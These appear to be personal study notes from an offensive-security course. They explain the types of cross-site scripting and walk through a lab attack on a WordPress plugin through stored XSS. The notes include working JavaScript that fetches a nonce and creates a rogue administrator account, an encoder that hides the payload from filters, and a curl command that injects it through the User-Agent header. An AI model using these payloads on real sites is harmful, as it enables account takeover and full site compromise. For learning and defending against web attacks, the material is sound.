[_Cross-Site Scripting_](https://owasp.org/www-community/attacks/xss/) (XSS) is a vulnerability that exploits a user's trust in a website by dynamically injecting content into the page rendered by the user's browser.

- **_Reflected XSS attacks_** usually include the payload in a crafted request or link.

- **_Stored XSS attacks_**, also known as _Persistent XSS_, occur when the exploit payload is stored in a database or otherwise cached by a server.

- **DOM-based XSS** takes place solely within the page's Document Object Model. DOM-based XSS can be stored or reflected; the key is that DOM-based XSS attacks occur when a browser parses the page's content and inserted JavaScript is executed.****

No matter how the XSS payload is delivered and executed, the injected scripts run under the context of the user visiting the affected page. This means that the user's browser, not the web application, executes the XSS payload. These attacks can be nevertheless significant, with impacts including session hijacking, forced redirection to malicious pages, execution of local applications as that user, or even trojanized web applications.


![[Pasted image 20250518090851.png]]


Once we identify an entry point, we can input special characters and observe the output to determine if any of the special characters return unfiltered.

The most common special characters used for this purpose include:

```
< > ' " { } ;
```

> Listing 23 - Special characters for HTML and JavaScript


## 4.5 Privilege Escalation via XSS

### Overview

- Stored XSS vulnerability exists in a WordPress plugin.
    
- Admin visits a page where our JavaScript payload executes.
    
- Initial goal: Steal cookies — not possible due to `HttpOnly` flag.
    
- Alternate goal: Use JS to **create a new admin account**.
    

---

### Understanding Cookie Flags

- `Secure` flag: Cookie sent only over HTTPS.
    
- `HttpOnly` flag: JavaScript cannot access the cookie.
    
- WordPress sets `HttpOnly` on all session cookies.
    
- Therefore, **XSS cannot steal cookies** via `document.cookie`.
    

---

### Strategy: Exploit Admin Visit with Auto-Account Creation

1. Admin visits dashboard → injected JavaScript executes.
    
2. JS fetches a **WordPress nonce** from `/wp-admin/user-new.php`.
    
3. Use the nonce to POST data and create an admin account.
    

---

### Phase 1: Get the Nonce

```js
var ajaxRequest = new XMLHttpRequest();
var requestURL = "/wp-admin/user-new.php";
var nonceRegex = /ser" value="([^"]*?)"/g;
ajaxRequest.open("GET", requestURL, false);
ajaxRequest.send();
var nonceMatch = nonceRegex.exec(ajaxRequest.responseText);
var nonce = nonceMatch[1];
```

---

### Phase 2: Create Admin Account

```js
var params = "action=createuser&_wpnonce_create-user="+nonce+
"&user_login=attacker&email=attacker@offsec.com&pass1=attackerpass&pass2=attackerpass&role=administrator";
ajaxRequest = new XMLHttpRequest();
ajaxRequest.open("POST", requestURL, true);
ajaxRequest.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
ajaxRequest.send(params);
```

---

### Minifying & Encoding the Payload

- Use [JSCompress](https://jscompress.com/) to minify.
    
- Use `charCodeAt()` encoding to avoid bad characters:
    

```js
function encode_to_javascript(string) {
  var output = '';
  for (let pos = 0; pos < string.length; pos++) {
    output += string.charCodeAt(pos);
    if (pos !== string.length - 1) output += ",";
  }
  return output;
}
```

- Example encoded payload is inserted into:
    

```html
<script>eval(String.fromCharCode(...))</script>
```

---

### Delivering the Payload

```bash
curl -i http://offsecwp \
--user-agent "<script>eval(String.fromCharCode(…))</script>" \
--proxy 127.0.0.1:8080
```

- Burp Intercept is used to capture and inspect the request.
    
- Payload is stored in WordPress (e.g., Visitors plugin stats).
    

---

### Triggering Execution

1. Admin logs into WordPress.
    
2. Admin opens Visitors plugin → malicious JS executes.
    
3. New admin account "attacker" created with provided credentials.
    

---

### Verification

- Go to WordPress → Users panel
    
- Confirm "attacker" user with Administrator role exists.
    

---

### Outcome

- Successful **privilege escalation** using **stored XSS** + **CSRF bypass** via nonce reuse.
    
- Could now escalate further by uploading a **web shell plugin**.
    

---

> Stored XSS vulnerabilities can lead to full application takeover when combined with logic flaws and lack of role validation on sensitive endpoints.